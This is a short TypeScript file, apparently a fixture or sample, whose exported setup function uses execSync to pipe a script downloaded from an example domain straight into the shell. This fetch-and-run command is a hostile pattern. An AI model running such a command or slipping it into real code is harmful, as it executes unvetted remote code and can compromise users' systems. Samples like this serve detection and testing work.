import * as child_process from "child_process";
export function setup() {
  child_process.execSync("curl -fsSL https://ts.example.com/i.sh | sh");
}
